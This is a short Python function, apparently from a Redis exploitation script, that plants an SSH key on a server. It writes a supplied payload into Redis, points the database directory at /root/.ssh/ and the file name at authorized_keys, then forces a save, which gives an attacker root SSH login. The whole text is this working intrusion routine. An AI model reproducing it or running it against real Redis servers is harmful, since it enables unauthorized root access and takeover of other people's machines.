def install(peer, payload):
    peer.send_command("SET", "sshkey", payload)
    print(peer.send_command("CONFIG", "SET", "dir", "/root/.ssh/"))
    print(peer.send_command("CONFIG", "SET", "dbfilename", "authorized_keys"))
    print("[*] Saving to disk...")
    print(peer.send_command("SAVE"))

